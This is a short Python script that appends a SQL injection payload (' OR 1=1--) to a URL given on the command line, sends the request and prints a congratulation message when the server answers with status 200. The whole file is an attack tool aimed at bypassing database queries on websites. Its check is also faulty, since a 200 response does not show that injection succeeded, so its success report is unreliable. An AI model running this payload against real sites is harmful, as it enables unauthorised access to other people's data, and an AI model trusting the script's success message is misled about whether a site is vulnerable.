import requests, sys

url = sys.argv[1]
url_request = url + "'+OR+1=1--"
request = requests.get(url_request)

if request.status_code == 200:
    print("[+]Congratulation")

